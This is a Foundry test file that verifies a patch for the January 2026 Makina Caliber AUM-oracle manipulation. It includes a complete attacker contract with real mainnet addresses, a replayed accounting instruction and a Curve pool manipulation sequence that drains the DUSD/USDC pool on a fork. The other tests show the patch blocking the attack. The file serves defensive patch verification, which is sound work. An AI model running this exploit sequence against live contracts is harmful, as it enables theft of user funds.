// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

// Patch verification for the Makina (Jan 2026) AUM-oracle manipulation.
//
// The fix (patch/fix.diff): Caliber.accountForPosition() / accountForPositionBatch() get an
// onlyAccountingAuthorized modifier (Makina's own fix, makina-core commit 618b8f3, with restricted
// accounting mode on): only the hub Machine's mechanic (outside recovery mode) or its security
// council may re-value a position. The patched runtime in patch/runtime/<address>.hex is the patched
// source compiled with the on-chain Caliber implementation's exact compiler settings, immutables
// carried over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode. It is etched over the Caliber implementation behind the
// Caliber beacon proxy.
//
// Run: _shared/run_poc.sh 2026-01-makina_exp --match-path test/makina_patch.sol -vv

interface IERC20P {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address recipient, uint256 amount) external returns (bool);
}

interface ICurvePoolNGP {
    function add_liquidity(uint256[] calldata amounts, uint256 min_mint_amount, address receiver) external returns (uint256);
    function exchange(int128 i, int128 j, uint256 dx, uint256 minDy) external returns (uint256);
    function remove_liquidity_one_coin(uint256 token_amount, int128 i, uint256 min_amount) external returns (uint256);
}

interface ICurve3PoolP {
    function add_liquidity(uint256[3] calldata amounts, uint256 min_mint_amount) external;
    function remove_liquidity_one_coin(uint256 token_amount, int128 i, uint256 min_amount) external;
}

interface ICurveMIMP {
    function add_liquidity(uint256[2] calldata amounts, uint256 min_mint_amount) external returns (uint256);
    function exchange(int128 i, int128 j, uint256 dx, uint256 minDy) external returns (uint256);
    function remove_liquidity_one_coin(uint256 token_amount, int128 i, uint256 min_amount) external returns (uint256);
}

interface ICaliberP {
    enum InstructionType {
        MANAGEMENT,
        ACCOUNTING,
        HARVEST,
        FLASHLOAN_MANAGEMENT
    }

    struct Instruction {
        uint256 positionId;
        bool isDebt;
        uint256 groupId;
        InstructionType instructionType;
        address[] affectedTokens;
        bytes32[] commands;
        bytes[] state;
        uint128 stateBitmap;
        bytes32[] merkleProof;
    }

    struct Position {
        uint256 lastAccountingTime;
        uint256 value;
        bool isDebt;
    }

    function accountForPosition(Instruction calldata instruction) external returns (uint256 value, int256 change);
    function getPosition(uint256 id) external view returns (Position memory);
    function hubMachineEndpoint() external view returns (address);
}

interface IMachineP {
    function lastTotalAum() external view returns (uint256);
    function updateTotalAum() external returns (uint256);
    function mechanic() external view returns (address);
    function securityCouncil() external view returns (address);
    function recoveryMode() external view returns (bool);
}

address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant DUSD = 0x1e33E98aF620F1D563fcD3cfd3C75acE841204ef;
address constant DUSD_USDC_POOL = 0x32E616F4f17d43f9A5cd9Be0e294727187064cb3;
address constant THREE_POOL = 0xbEbc44782C7dB0a1A60Cb6fe97d0b483032FF1C7;
address constant THREE_POOL_LP = 0x6c3F90f043a72FA612cbac8115EE7e52BDe6E490;
address constant MIM_POOL = 0x5a6A4D54456819380173272A5E8E9B9904BdF41B;
address constant MIM = 0x99D8a9C45b2ecA8864373A26D1459e3Dff1e17F3;
address constant CALIBER = 0xD1A1C248B253f1fc60eACd90777B9A63F8c8c1BC; // beacon proxy
address constant CALIBER_IMPL = 0x06147e073B854521c7B778280E7d7dBAfB2D4898; // vulnerable implementation
address constant MACHINE = 0x6b006870C83b1Cd49E766Ac9209f8d68763Df721;
uint256 constant POSITION_ID = 329_781_725_403_426_819_283_923_979_544_582_973_776;

/// The allowlisted accounting instruction replayed by the attack (test/makina_exp.sol).
library MakinaInstruction {
    function build() internal pure returns (ICaliberP.Instruction memory instruction) {
        address[] memory affectedTokens = new address[](3);
        affectedTokens[0] = 0x6B175474E89094C44Da98b954EedeAC495271d0F; // DAI
        affectedTokens[1] = USDC;
        affectedTokens[2] = 0xdAC17F958D2ee523a2206206994597C13D831ec7; // USDT

        bytes32[] memory commands = new bytes32[](11);
        commands[0] = 0x70a082310104ff0000000004fd5abf66b003881b88567eb9ed9c651f14dc4771;
        commands[1] = 0x6d5433e6010406ff00000004836c9007dbd73fcfc473190304c72b7e39babb91;
        commands[2] = 0xcc2b27d7810406ff000000845a6a4d54456819380173272a5e8e9b9904bdf41b;
        commands[3] = 0x62de91e9018405ff000000046e2ed2f457c41f38556ab0c2b1185cc9e6563d8d;
        commands[4] = 0x18160ddd01ff0000000000086c3f90f043a72fa612cbac8115ee7e52bde6e490;
        commands[5] = 0x4903b0d10105ff0000000005bebc44782c7db0a1a60cb6fe97d0b483032ff1c7;
        commands[6] = 0x4903b0d10106ff0000000006bebc44782c7db0a1a60cb6fe97d0b483032ff1c7;
        commands[7] = 0x4903b0d10107ff0000000007bebc44782c7db0a1a60cb6fe97d0b483032ff1c7;
        commands[8] = 0xaa9a091201050408ff000000836c9007dbd73fcfc473190304c72b7e39babb91;
        commands[9] = 0xaa9a091201060408ff000001836c9007dbd73fcfc473190304c72b7e39babb91;
        commands[10] = 0xaa9a091201070408ff000002836c9007dbd73fcfc473190304c72b7e39babb91;

        bytes[] memory state = new bytes[](9);
        state[0] = "";
        state[1] = "";
        state[2] = "";
        state[3] = abi.encode(0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff);
        state[4] = hex"000000000000000000000000d1a1c248b253f1fc60eacd90777b9a63f8c8c1bc";
        state[5] = abi.encode(0x00000000000000000000000000000000);
        state[6] = abi.encode(0x00000000000000000000000000000001);
        state[7] = abi.encode(0x00000000000000000000000000000002);
        state[8] = "";

        bytes32[] memory merkleProof = new bytes32[](7);
        merkleProof[0] = 0xa7a3f0f3dbca12895d1f9424e8d0a924d50c92edfec3f817082763f73cb4cd5a;
        merkleProof[1] = 0xf326b46750aa6deec7344bb6f7243a395bcfde2680300e16f1bbff78672cbf3c;
        merkleProof[2] = 0x8c6626860a4b2368ed8caf9fd5b14b90d151c3ca390b7aff38dfe7003b5d421d;
        merkleProof[3] = 0x166be3838e86d1af766aeb93493d81b89e564c96c2f8decb94b400912de6afed;
        merkleProof[4] = 0xede17ea0feb39c3e2c3b900b4a95f239f010c251afb46a89984d868151c5b209;
        merkleProof[5] = 0xbf97f0d554ad3b05a210efb4de2a4930747e423e87b1fb139b63fcc94f17e286;
        merkleProof[6] = 0xae44b282d93e68621a7e6efa1e9b9893cc74b52a65196a60693a9e325c0fc401;

        instruction = ICaliberP.Instruction({
            positionId: POSITION_ID,
            isDebt: false,
            groupId: 0,
            instructionType: ICaliberP.InstructionType.ACCOUNTING,
            affectedTokens: affectedTokens,
            commands: commands,
            state: state,
            stateBitmap: 41_206_067_869_332_392_060_018_018_868_690_681_856,
            merkleProof: merkleProof
        });
    }
}

/// The DeFiHackLabs attack from test/makina_exp.sol, moved into its own contract (as the Playground's
/// synthetic MakinaExploit does) so it can run against both versions.
contract MakinaAttacker {
    address private immutable receiver;

    constructor(address receiver_) {
        receiver = receiver_;
    }

    function run() external {
        IERC20P(USDC).approve(DUSD_USDC_POOL, type(uint256).max);
        IERC20P(USDC).approve(THREE_POOL, type(uint256).max);
        IERC20P(DUSD).approve(DUSD_USDC_POOL, type(uint256).max);
        IERC20P(THREE_POOL_LP).approve(MIM_POOL, type(uint256).max);
        IERC20P(THREE_POOL_LP).approve(THREE_POOL, type(uint256).max);
        IERC20P(MIM).approve(MIM_POOL, type(uint256).max);

        runExploit();
        runExploit();

        IERC20P(USDC).transfer(address(0xdEaD), 280_000_000 * 1e6); // "repay" the flash loan
        uint256 finalBalance = IERC20P(USDC).balanceOf(address(this));
        if (finalBalance > 0) IERC20P(USDC).transfer(receiver, finalBalance);
    }

    function runExploit() private {
        uint256[] memory amounts2 = new uint256[](2);
        amounts2[0] = 100_000_000 * 1e6;
        ICurvePoolNGP(DUSD_USDC_POOL).add_liquidity(amounts2, 0, address(this));
        ICurvePoolNGP(DUSD_USDC_POOL).exchange(0, 1, 10_000_000 * 1e6, 0);

        uint256[3] memory amounts3 = [uint256(0), 170_000_000 * 1e6, 0];
        ICurve3PoolP(THREE_POOL).add_liquidity(amounts3, 0);

        uint256[2] memory mimAmounts = [uint256(0), 30_000_000 ether];
        ICurveMIMP(MIM_POOL).add_liquidity(mimAmounts, 0);
        uint256 mimFromRemove = ICurveMIMP(MIM_POOL).remove_liquidity_one_coin(15_000_000 ether, 0, 0);
        uint256 mimFromExchange = ICurveMIMP(MIM_POOL).exchange(1, 0, 120_000_000 ether, 0);

        ICaliberP(CALIBER).accountForPosition(MakinaInstruction.build());
        IMachineP(MACHINE).updateTotalAum();

        ICurvePoolNGP(DUSD_USDC_POOL).exchange(1, 0, IERC20P(DUSD).balanceOf(address(this)), 0);
        ICurvePoolNGP(DUSD_USDC_POOL).remove_liquidity_one_coin(IERC20P(DUSD_USDC_POOL).balanceOf(address(this)), 0, 0);

        ICurveMIMP(MIM_POOL).exchange(0, 1, mimFromExchange, 0);
        ICurveMIMP(MIM_POOL).remove_liquidity_one_coin(IERC20P(MIM_POOL).balanceOf(address(this)), 1, 0);
        ICurveMIMP(MIM_POOL).exchange(0, 1, mimFromRemove, 0);
        ICurve3PoolP(THREE_POOL).remove_liquidity_one_coin(IERC20P(THREE_POOL_LP).balanceOf(address(this)), 1, 0);

        ICaliberP(CALIBER).accountForPosition(MakinaInstruction.build());
        IMachineP(MACHINE).updateTotalAum();
    }
}

contract MakinaPatchTest is Test {
    uint256 constant SEED = 280_000_000 * 1e6;
    string constant PATCHED_RUNTIME = "patch/runtime/0x06147e073b854521c7b778280e7d7dbafb2d4898.hex";
    bytes4 constant UNAUTHORIZED_CALLER = bytes4(keccak256("UnauthorizedCaller()"));

    address receiver = makeAddr("profitReceiver");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 24_273_362 - 1); // block before attack (same as the PoC)
        vm.label(CALIBER, "Caliber");
        vm.label(CALIBER_IMPL, "CaliberImpl");
        vm.label(MACHINE, "Machine");
        vm.label(DUSD_USDC_POOL, "DUSD/USDC pool");
        _restoreUnrecordedState();
    }

    /// The fork state (anvil_state.json) is a sparse dump of what the original attack touched. The new
    /// check reads three slots the attack never read; restore their real values at block 24,273,361
    /// (eth_getStorageAt on an archive node; same values as patch.json's storageOverrides).
    function _restoreUnrecordedState() internal {
        // Caliber proxy, ERC-7201 CaliberStorage._hubMachineEndpoint
        vm.store(CALIBER, 0x32461bf02c7aa4aa351cd04411b6c7b9348073fbccf471c7b347bdaada044b00, bytes32(uint256(uint160(MACHINE))));
        // Machine proxy, ERC-7201 MakinaGovernableStorage._mechanic / ._securityCouncil
        vm.store(MACHINE, 0x7e702089668346e906996be6de3dfc0cb2b0c125fc09b3c0391871825913e000, bytes32(uint256(uint160(0x425BbC2cfF0c7E7960baA9BaC2f0Cb67B41d3beF))));
        vm.store(MACHINE, 0x7e702089668346e906996be6de3dfc0cb2b0c125fc09b3c0391871825913e001, bytes32(uint256(uint160(0x89faa3b02EF5aB185b8ACE489Af62748ACB50Afc))));
    }

    function _applyPatch() internal {
        vm.etch(CALIBER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (MakinaAttacker attacker) {
        attacker = new MakinaAttacker{salt: bytes32(uint256(0x6d616b696e61))}(receiver);
        deal(USDC, address(attacker), SEED);
    }

    /// Control: on the original Caliber the attack drains the DUSD/USDC pool.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = IERC20P(USDC).balanceOf(DUSD_USDC_POOL);
        MakinaAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = IERC20P(USDC).balanceOf(receiver);
        emit log_named_decimal_uint("vulnerable: attacker profit (USDC)", profit, 6);
        emit log_named_decimal_uint("vulnerable: pool USDC before", poolBefore, 6);
        emit log_named_decimal_uint("vulnerable: pool USDC after", IERC20P(USDC).balanceOf(DUSD_USDC_POOL), 6);
        assertGt(profit, 4_000_000 * 1e6, "vulnerable Caliber: attacker nets > 4M USDC");
    }

    /// The patched Caliber: the same attack reverts at accountForPosition(); nothing is re-valued.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = IERC20P(USDC).balanceOf(DUSD_USDC_POOL);
        uint256 aumBefore = IMachineP(MACHINE).lastTotalAum();
        uint256 posBefore = ICaliberP(CALIBER).getPosition(POSITION_ID).value;

        MakinaAttacker attacker = _newAttacker();
        vm.expectRevert(UNAUTHORIZED_CALLER);
        attacker.run();

        emit log_named_decimal_uint("patched: pool USDC before", poolBefore, 6);
        emit log_named_decimal_uint("patched: pool USDC after", IERC20P(USDC).balanceOf(DUSD_USDC_POOL), 6);
        emit log_named_uint("patched: lastTotalAum", IMachineP(MACHINE).lastTotalAum());
        assertEq(IERC20P(USDC).balanceOf(receiver), 0, "attacker must not profit");
        assertEq(IERC20P(USDC).balanceOf(DUSD_USDC_POOL), poolBefore, "pool keeps its USDC");
        assertEq(IMachineP(MACHINE).lastTotalAum(), aumBefore, "NAV (and so the DUSD rate oracle) not inflated");
        assertEq(ICaliberP(CALIBER).getPosition(POSITION_ID).value, posBefore, "position not re-valued");
    }

    /// The patch keeps accounting working for the protocol's own operators: the mechanic re-values the
    /// position at its honest value and the NAV refresh still works; any other caller is rejected.
    function test_patched_mechanicCanStillAccount() public {
        _applyPatch();
        assertEq(ICaliberP(CALIBER).hubMachineEndpoint(), MACHINE);
        address mechanic = IMachineP(MACHINE).mechanic();
        address council = IMachineP(MACHINE).securityCouncil();
        assertFalse(IMachineP(MACHINE).recoveryMode());
        uint256 posBefore = ICaliberP(CALIBER).getPosition(POSITION_ID).value;
        uint256 aumBefore = IMachineP(MACHINE).lastTotalAum();

        vm.warp(block.timestamp + 1);
        vm.prank(mechanic);
        (uint256 value,) = ICaliberP(CALIBER).accountForPosition(MakinaInstruction.build());
        emit log_named_uint("position value before", posBefore);
        emit log_named_uint("position value re-accounted by mechanic", value);
        assertEq(ICaliberP(CALIBER).getPosition(POSITION_ID).value, value, "position updated");
        assertEq(ICaliberP(CALIBER).getPosition(POSITION_ID).lastAccountingTime, block.timestamp, "accounting time updated");
        assertApproxEqRel(value, posBefore, 0.05e18, "honest value, no jump");

        vm.prank(council);
        ICaliberP(CALIBER).accountForPosition(MakinaInstruction.build());

        uint256 aum = IMachineP(MACHINE).updateTotalAum();
        emit log_named_uint("lastTotalAum before", aumBefore);
        emit log_named_uint("lastTotalAum after", aum);
        assertApproxEqRel(aum, aumBefore, 0.01e18, "NAV refresh still works, honest value");

        vm.prank(makeAddr("stranger"));
        vm.expectRevert(UNAUTHORIZED_CALLER);
        ICaliberP(CALIBER).accountForPosition(MakinaInstruction.build());
    }
}
